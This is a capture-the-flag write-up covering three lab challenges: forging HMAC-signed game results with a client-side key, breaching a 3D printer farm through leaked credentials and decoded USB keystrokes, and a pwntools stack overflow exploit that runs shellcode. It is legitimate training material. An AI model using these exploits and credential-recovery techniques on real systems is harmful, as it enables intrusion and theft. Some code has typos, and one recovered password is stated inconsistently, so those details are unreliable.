# Subterranean Chamber / Satellite Assembly
## 3D Jigsaw Puzzle
*Difficulty: 2 snowflakes* | *Vulnerabilities covered: Insufficient client data validation, signing key exposure*

This challenge is based on a game where displaced blocks need to be positioned into their correct positions in 3D space. Different levels of difficulties (2 to 9) are available depending on the heights of the block structures in the final positions. To win, the player needs to complete the task within the time limit, ranging from 25s for level 2 to 23m 45s for level 9.

![Level 9](files/SubterraneanChamber/Level9.png)

We can observe in the browser's Developer Tools that this application's code `game.bundle.js` is bundled and obfuscated, which makes its program logic difficult to understand just by reading it directly. Fortunately, the source map for this file `game.bundle.js.map` is downloaded automatically during the loading of this application. This file allows the original file containing human-understandable variable and function names to be reconstructed, which the author's Firefox browser did by default. This reconstructed file has been saved to [game.js](files/SubterraneanChamber/game.js) for further analysis.

We observe that this application makes no calls to the server during the running of a round of the game and at the end. Also, manually editing variables and calling functions at runtime using the developer console is more challenging since the browser identifies with function names and variables from the bundled file and not from the original source code. It is not entirely clear what variables and functions from the original source code maps to in the bundled code. This makes runtime tampering harder. The most promising way forward is to read the reconstructed code [game.js](files/SubterraneanChamber/game.js). 

How does the client inform the server of a win?

There is a `checkWin()` function that appears to check if the game is complete by calling another function `postLevelResult()`.

```
function checkWin() {
  if (gameFinished) {
    return;
  }

  const isComplete = pieceMeshes.every(
    (piece) => piece.userData.slot && piece.userData.slot.userData.floor === piece.userData.requiredFloor
  );
  if (isComplete) {
    gameFinished = true;
    clearGameTimer();
    updateTimerDisplay();
    setTimeout(() => {
      const elapsedMs = Math.max(0, Date.now() - gameStartMs);
      postLevelResult(currentLevels, elapsedMs)
        .then((message) => {
          alert(message);
        })
        .catch((error) => {
          alert(error.message || "Failed to submit result");
        });
    }, 50);
  }
}
```

The function `postLevelResult()` sends a POST request to `/api/level-result` with a JSON structure in the body. The request sends information about the level and elapsed time and includes a signature.

```
async function postLevelResult(level, elapsedMs) {
  const signature = await createResultSignature(level, elapsedMs);
  const response = await fetch("/api/level-result", {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
    },
    body: JSON.stringify({
      level,
      elapsedMs,
      signature,
    }),
  });

  const data = await response.json().catch(() => ({}));

  if (!response.ok) {
    throw new Error(data.message || "Failed to submit result");
  }

  return typeof data.message === "string" ? data.message : "success";
}
```

How is this signature generated? The function `createResultSignature()` creates the signature using the signing key "`Pr377ySur37hisIsS3cur3`" declared earlier on in this file.

```
async function createResultSignature(level, elapsedMs) {
  const encoder = new TextEncoder();
  const keyData = encoder.encode(RESULT_SIGNING_KEY);
  const payload = encoder.encode(`${level}:${elapsedMs}`);
  const cryptoKey = await crypto.subtle.importKey(
    "raw",
    keyData,
    { name: "HMAC", hash: "SHA-256" },
    false,
    ["sign"]
  );
  const signatureBuffer = await crypto.subtle.sign("HMAC", cryptoKey, payload);
  return Array.from(new Uint8Array(signatureBuffer), (byte) => byte.toString(16).padStart(2, "0")).join("");
}
```

```
const RESULT_SIGNING_KEY = "Pr377ySur37hisIsS3cur3";
```

We would presume that the variables `level` and `elapsedMs` are integers, where the former is the difficulty level and the latter the time in milliseconds it took to complete the task. The signature appears to be a SHA256 HMAC computed over a string of format `<level>:<elapsedMs>`, so if the player completes the task in 50s at level 4, this string would read "`4:50000`". We wrote a  short helper script [forgesignature.py](files/SubterraneanChamber/forgesignature.py) that computes and prints out the signature given the secret signing key and message.

With these gathered information, we probed the API in various ways and observed its response.

### Test 1: Incorrect key

Here we attempted to send over a payload using `curl` with misspelt key (`elapseMs` instead of `elapsedMs`). The signature was incorrect and no session cookie was specified. The server informed us that the payload was invalid. So the server is checking the payload.

```
$ curl -X POST "https://jigsaw.2026.holidayhackchallenge.com/api/level-result" -H "Content-Type: application/json" -d '{"level": 4, "elapseMs": 100000, "signature": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"}' 
{"message":"Invalid payload"}
```

### Test 2: Incorrect signature

Then we sent a payload in the correct format but with an incorrect signature. The server proceeds to verify the signature and informed us that the signature was invalid.

```
$ curl -X POST "https://jigsaw.2026.holidayhackchallenge.com/api/level-result" -H "Content-Type: application/json" -d '{"level": 4, "elapsedMs": 100000, "signature": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"}'
{"message":"Invalid signature"}
```

### Test 3: Correct signature

What if we sent the correct signature? Using the same values for the difficulty level and elapsed time, we generated the signature using our [forgesignature.py](files/SubterraneanChamber/forgesignature.py) script. The signature validates. 

```
$ curl -X POST "https://jigsaw.2026.holidayhackchallenge.com/api/level-result" -H "Content-Type: application/json" -d '{"level": 4, "elapsedMs": 100000, "signature": "b962518c20b515fc927e78f9750fd3b5149668ec67344599eb23ddc098535231"}' 
{"message":"success"}
```

The server seems happy with what we sent so far. We're ready to attempt Level 9!

### Final Level

We switched to Burp so that the session cookie can be easily reused for the POST request to the `/api/level-result` endpoint. Having ensured that the `Content-Type` header was also set correctly, we sent over the following payload:

```
{"level": 9, "elapsedMs": 2000, "signature": "4498da6f705137784f0cb2f5fbb020916be12a0ff45eb42ca0ad3aa5247d7861"}
```

Unfortunately, we got this response:

```
{"message":"cheating is not allowed"}
```

Well, it is not realistic for sure to complete the task at Level 9 in 2 seconds! What if we sent a more realistic value?

After a couple more trials, the payload below was found to work. The total time permitted for Level 9 is 23m 45s, which is the same as 1425000 milliseconds. In this payload, we informed the server that we had completed the challenge right on the dot.

```
{"level": 9, "elapsedMs": 1425000, "signature": "705a24a00467ead887885f594253d531718322acd5a02c04fdccb8a1ecfbc896"}
```

The server responds to inform us that we did well! 

```
{"message":"wow, well done"}
```

We also collected the translation for **Inscription 3**:

>**The artifact reveals the sealed gaze.**

## 3D Printer
*Difficulty: 4 snowflakes* | *Vulnerabilities and topics covered: Lack of firmware protection, broken API authorization, credential leakage, keylogging, USB traffic sniffing*

The 3D printers in the HomeForge printing farm will not stop printing and its emergency stop button is locked behind MFA, which nobody knows how to get past. Piney Sappington informs us that there might be an additional printer besides the five that he knows of, and it is our task to discover it. We need to put a stop to the wayward printers.

The home page for this printing farm has quite a number of links to explore. A total of five printers are shown here, with live feeds available for viewing. Only the feeds for Printer1 to  Printer4 are accessible. We get an error page saying "Hidden for security reasons" when we try to access the MFA printer's feed.

![Home](files/SubterraneanChamber/main.png)

There are links to the Maintenance and Admin login pages at the top navigation bar, but we do not have the credentials for these pages yet.

![Changelog](files/SubterraneanChamber/changelog.png)

The Changelog page has links to the printer's firmware for download. Only firmware for version 1.2.4 ([firmware_arm.1.2.4.bin](files/SubterraneanChamber/firmware_arm.1.2.4.bin)) is available. Some interesting strings were found when we ran the `strings` tool on this file.

```
HTTP server started on port 8080
Booting 3D printer firmware...
Firmware version: v1.4.2
/api/devicelist
/api/pause
/api/abort
/api/print
/api/feed
/api/status
Unexpected reloc type in static binary.
Fatal glibc error: Cannot allocate TLS block
cxa_atexit.c
...
glibc.rtld.optional_static_tls
Printer-A
192.168.1.10
Printer-B
192.168.1.11
OrbitalWorkshopWiFi
SuperSecret123
v1.4.2
CAk[S
GCC: (Debian 14.2.0-19) 14.2.0
...
```

There are credentials for what looks like the WiFi access point. And there is a listing of API endpoints, some of which are not found on the main page.

The endpoint `/api/devicelist` provided us with an interesting list of printer names without the need for any additional credentials.

```
{"devices":["Printer1","Printer2","Printer3","Printer4","MFA","Maintenance"]}
```

So it looks like there is a sixth printer named "Maintenance". If we go back to the home page, we observe in the HTML source that links to the the status, info and live feed are of the forms `/api/status/<printer name>`, `/api/info/<printer name>` and `/api/feed/<printer name>`. What if we tried to access the Maintenance printer's API endpoints?

The `/api/feed/Maintenance` endpoint returned a link to points to a video:

```
{"device":"Maintenance","feed":"/static/Maintenance.mp4"}
```

There is indeed a video at `/static/Maintenance.mp4`, which shows the credentials for the Maintenance page:  **`maintenance:t3T9cBZ8X7vmh3JP`**.

![Maintenance video](files/SubterraneanChamber/maintenancepassword.png)

The credentials got us into the Maintenance Center.

![Maintenance video](files/SubterraneanChamber/MaintenanceCtr.png)

There are power-off buttons for the five printers but clicking them all gave the "IP not allowed" error.

There are links to USB Diagnostic Captures for all printers at `/net/<printer name>.zip` , but only the link for the MFA printer worked (the link for `Maintenance.zip` did not work either). We downloaded [MFA.zip](files/SubterraneanChamber/MFA.zip), which contains a capture file named MFA.pcapng. USB traffic captures can be analyzed in Wireshark.

USB traffic captures identify the host machine as "host" and the device as an address in the format "X.Y.Z", where X, Y and Z are positive integers. In this capture we observe the presence of various devices with addresses of the form 2.2.X. We can filter for traffic to and from a certain device using the Wireshark filter `usb.addr == 2.2.X`. This is a summary of the traffic pattern observed for various device addreses:

- 2.2.0 - only 6 packets, does not seem very interesting
- 2.2.1 - 241 packets in total, mostly of "URB_INTERRUPT in" type, with packets alternating directions most of the time; the majority of packets are either 64 or 72 bytes in size
- 2.2.2 - 123905 packets in total, mostly of "URB_BULK out" type; clear text such as "G28 ; home all axes", "G21; set units to millimeter", etc observed in some packets; could this be a 3D printer?
- 2.2.5 - 55030 packets in total, mostly of "URB_INTERRUPT in" type, with packets alternating directions most of the time
- 2.2.6 - 124933 packets in total, mostly of "URB_BULK in" type; clear text such as "echo:Marline 2.1.2", "echo:SD card ok", etc observed in some packets; the majority of packets are either 64 or 67 bytes in size 
- 2.2.10 - only 6 packets, does not seem very interesting

"URB_INTERRUPT in" packets usually are small fast messages from HID devices such as keyboards and mice. Traffic going to and from 2.2.1 and 2.2.5 are likely to be from these devices. Keyboard traffic may reveal keystrokes and possibly login credentials. The time duration covered by these captures is about 90-100s and it would be reasonable to presume that mouse events are typically more numerous than a keyboard's due to the larger amount of information sent to the host. Hence we would prioritize analysis on traffic from **2.2.1**.

First we extract the keyboard scan code data and dump it to the file [MFAcapdata](files/SubterraneanChamber/MFAcapdata) using a command mentioned in [this CTF writeup](https://ctftime.org/writeup/39870):

```
$ tshark -r MFA.pcapng -Y 'usb.capdata && usb.data_len == 8 && usb.src == 2.2.1' -T fields -e usb.capdata > MFAcapdata
```

```
$ cat MFAcapdata 
0000130000000000
0000000000000000
0000150000000000
0000000000000000
00000c0000000000
0000000000000000
0000110000000000
0000000000000000
...
```

We wrote a very simplified script [usbkey.py](files/SubterraneanChamber/usbkey.py) based on the one [here](https://humble-raptor-f30.notion.site/Wireshark-USB-Capture-Analysis-1394c8e523768001a873fd938b1d3694) to decode these codes and print out the sequence.

```
$ python usbkey.py MFAcapdata 
0000130000000000
0000150000000000
00000c0000000000
0000110000000000
0000170000000000
0000040000000000
0000070000000000
0000110000000000
00000c0000000000
0000110000000000
00002a0000000000
unknown code 2a
0000100000000000
00002b0000000000
unknown code 2b
0000130000000000
0000220000000000
0000210000000000
0000160000000000
0000040000000000
00001f0000000000
0000100000000000
0000190000000000
00000b0000000000
00000f0000000000
0000140000000000
00000a0000000000
00000e0000000000
00001b0000000000
00000d0000000000
00001e0000000000
0000280000000000
printadninUNKmUNKp54sa2mvhlqgkxj1
```

There is are two codes `0x2a` and `0x2b` unrecognized by our script. These probably are non-printable characters. The [list here](https://gist.github.com/MightyPork/6da26e382a7ad91b5496ee55fdc73db2) tells us that these are the BACKSPACE and TAB characters. So we can infer from the keystroke sequence that the printer admin typed `printadnin` then BACKSPACE when he realized the typo, and then pressed the `m` key. He continued and TAB-ed to the password field and entered the password. His username is spelt wrongly anyway. It should be `printadmin`. The credentials **`printadmin:p54sa2mvhlqgkxj1p54sa2mvhlqgkxj1`** got us past the Admin login and onto the MFA page.

![MFA page](files/SubterraneanChamber/MFAVerification.png)

The next task is to obtain the MFA code from the USB traffic. The device at address **2.2.2** is likely to be a 3D printer since most of the traffic is of type "URB_BULK out", consistent with the need to transfer data out of the host to the printer. 3D printer commands are in the form of G-code, which gets sent in the USB capture data field. Once we have the G-codes we should be about to reconstruct the 3D object.

To extract the codes, we apply the filter `usb.addr == "2.2.2" && usb.capdata` in Wireshark and export the packets in JSON format via the menu item File>Export Packet Dissections>As JSON. We have compressed and save it as [capture-2.2.2.gz](files/SubterraneanChamber/capture-2.2.2.gz). Another script [gengcode.py](files/SubterraneanChamber/gengcode.p) (developed with some AI help) then extracts the commands in the capture data field and outputs it to the G-code file [capture-2.2.2.gcode](files/SubterraneanChambercapture-2.2.2.gcode). The physical object can be visualized by uploading this file to any online tool, such as [ImagetoSTL](https://imagetostl.com/) or [NC Viewer](https://ncviewer.com/), that understands the format.

![NC viewer](files/SubterraneanChamber/ncviewer-2.2.2-gcode.png)

From here we obtain the MFA code **7694-3018**. After providing the code, we get access to the Emergency Shutdown page and can finally put a stop to the operations.

![Emergency stop](files/SubterraneanChamber/PrintAdminEmergencyStop.png)

![Emergency stop](files/SubterraneanChamber/PrintAdminOperationsStopped.png)

## Buffer Overflow
*Difficulty: 4 snowflakes* | *Vulnerabilities and topics covered: Buffer overflow, exploit development*

This 9-step challenge is the sequel to [Reversing Introduction](GrandGallery.md#Reversing%20Introduction) from the Grand Gallery. Here we go through the process of exploiting a buffer overflow vulnerability in the same target binary in order to produce an unexpected behaviour. Once again all the key tools are provided in-browser and there is no need to work outside of it to solve this challenge.

**Step 1: Identify the Architecture**
*Before we can exploit a binary, we need to understand what it is to set the correct context. Let's start by identifying the architecture of the binary. The binary in question is at `/opt/target_binary`. Use the code snippet below in the Exploit tab to load the binary with pwntools and print its architecture.*

To find the architecture, we copy and paste the provided the following code snippet into the left text area of the Exploit Editor and run the code.

```
from pwn import *
elf = ELF('/opt/target_binary')
```

The output tell us that the architecture is **`i386-32-little`**.

**Step 2: Connect to the Binary**
*Let's start by running the binary and seeing what it outputs.  
Write a pwntools script in the `Exploit` tab that starts the process and receives its initial output.  
Click **Run** in the Exploit tab to execute your script. What program does this binary claim to be?*

Once again, the code for starting the process and printing out its output is provided. We just need to run it to see its output.

```
from pwn import *
p = process('/opt/target_binary') 
print(p.recvall(timeout=2).decode())
```

![Run process](files/SubterraneanChamber/OverflowStep2.png)

**Step 3: Navigate to the Vulnerable Function**
*The binary has a hidden debug menu. The input check is: `(user_input % 42) == 0`,  
so sending `42` unlocks the debug menu. From there, option `2` takes you to  
the vulnerable `func_block_verification` function.  
Use `sendline(b'')` to send input to the process to navigate through the menu.*

To provide user input, we insert two lines into the code from the previous step and allow it to run. Indeed the debug menu got activated.

```
from pwn import *
p = process('/opt/target_binary')
p.sendline(b'42')
p.sendline(b'2')
print(p.recvall(timeout=2).decode())
```

![Send input](files/SubterraneanChamber/OverflowStep3.png)

**Step 4: Crash the Binary!**
*The binary is vulnerable to a stack buffer overflow.  
Time to overflow the buffer and cause a segmentation fault. The source buffer allows 512 bytes of user input,  
but the destination buffer inside `func_block_verification` is only **128 bytes**, but `strcpy`  
will copy everything you give it. Send 200 'A' bytes and watch it crash.  
Look for **"Segmentation fault"** in the exploit output. That means you've  
overwritten the saved return address on the stack!*

To crash the binary, we add one more line that sends 200 `A`s as input. We see that the process had crashed as shown in the screenshot below.

```
from pwn import *
p = process('/opt/target_binary')
p.sendline(b'42')
p.sendline(b'2')
p.sendline(b'A' * 200)
print(p.recvall(timeout=2).decode())
```

![Segfault](files/SubterraneanChamber/OverflowStep4.png)

**Step 5: Attach GDB to See the Registers**
*Now confirming the vulnerability, we need to find the exact offset to EIP (the instruction pointer) so we can control it precisely. This is where GDB comes in.  
Add `gdb.attach(p)` to your script **before** sending the payload. The platform  
will intercept this call and run GDB in batch mode, capturing register state at  
the crash. A **GDB Output** panel will appear on the right showing the results.  
Look at the **GDB Output** panel. What value is stored in the `eip` register when it crashes?*

In this step we insert the line `gdb.attach()` to attach GDB to see the registers. We see from the screenshot here that the value `0x41414141` (all `A`s) is stored in the `eip` register when the binary crashed.

```
from pwn import *
p = process('/opt/target_binary')
gdb.attach(p) 
p.sendline(b'42')
p.sendline(b'2')
p.sendline(b'A' * 200)
p.recvall(timeout=3)
```

![GDB](files/SubterraneanChamber/OverflowStep5.png)

**Step 6: Find the Exact Offset to EIP**
*Instead of 'A' \* 200, use pwntools' `cyclic(200)` to generate a unique De Bruijn  
pattern. Each 4-byte sequence in the pattern is unique, so you can identify exactly  
which bytes landed in EIP.*
  
*In the GDB panel, note the value in `eip` (the fault address the CPU tried to jump to). Then compute:  `cyclic_find(0x<value_in_eip>)`. What is the offset? (enter just the number)*

Instead of sending 200 `A`s, we send a 200-byte sequence that is unique for every 4-byte sub-sequence. From the crash data, we note that the value of `eip` is `0x6261616b` at the time of crash. Its offset is **140**. 

```
from pwn import *
p = process('/opt/target_binary')
gdb.attach(p) 
p.sendline(b'42')
p.sendline(b'2')
p.sendline(cyclic(200))
p.recvall(timeout=3)
print(cyclic_find(0x6261616b))
print(cyclic_find(0x6261616c))
```

![Cyclic](files/SubterraneanChamber/OverflowStep6.png)

**Step 7: Find the Exact Offset to ESP**
*We need to put our payload somewhere in memory and then jump to it. A common technique is to jump to the stack, where our input is. To do that, we need to find the offset to ESP (the stack pointer) at the time of the crash. Use the same cyclic pattern and GDB output to find the value in ESP and compute the offset with `cyclic_find()`. What is the offset to ESP? (enter just the number)*

We see from the stack dump from the screenshot above that the first pattern observed is `0x6261616c`, which is where the top of the stack is, and where `esp` is pointing to. Using the same script, we note that this is at offset **144**.

**Step 8: Control EIP — Own the Return Address**
*Controlling EIP means you control where the program will jump after the function returns. This is the core of stack-based exploitation. Now that you know the offset is 140 bytes, you can craft a payload that puts a controlled value directly into EIP. However we need an instruction pointer value to jump to. Find a useful address in the binary that instructs the CPU to jump to the stack (where your payload is). The `func_trampoline` function has a `jmp esp` instruction, which is perfect for this. Find its address and submit it as the answer.*

To find out the address of the `jmp esp` function, we will disassemble `func_trampoline` and inspect the output. As we can see from the output below, the `jmp esp` instruction is at address **`0x08049220`**.

```
from pwn import *
elf = ELF('/opt/target_binary')
func = elf.functions[]'func_trampoline']
print(elf.disasm(func.address, func.size))
```

![JMP ESP](files/SubterraneanChamber/OverflowStep8.png)

**Step 9: Craft a Final Exploit Payload**
*Now that you know the offset to EIP and have a useful gadget address, craft a final payload that overwrites EIP with the address of `jmp esp` and then places some shellcode on the stack after it. Use pwntools' `asm(shellcraft.sh())` to generate your shellcode. Remember to add `p.interactive()` at the end of your script when you run your final exploit. If it runs it should spawn a shell (you'll see a new prompt in the output).*

The value of `eip` holds the address of the next instruction the program would execute. Since we want execution to jump to the `jmp esp` instruction, the address `0x08049220` should be in the `eip` register, i.e. at offset 140 of our payload. This architecture is little-endian, so we see here that the address bytes in the payload need to be arranged least-significant byte first (`b'\x20\x92\x04\x08'`). What follows will be the shellcode, since `esp` points to the offset 144.

```
from pwn import *
p = process('/opt/target_binary')
gdb.attach(p) 
p.sendline(b'42')
p.sendline(b'2')

payload = b'A' * 140
payload += b'\x20\x92\x04\x08'
payload += asm(shellcraft.sh())
p.sendline(payload)

p.recvall(timeout=3)
p.interactive
```

With this, we have successfully exploited the binary and started a shell!

![JMP ESP](files/SubterraneanChamber/OverflowPayload.png)

![JMP ESP](files/SubterraneanChamber/OverflowShell.png)





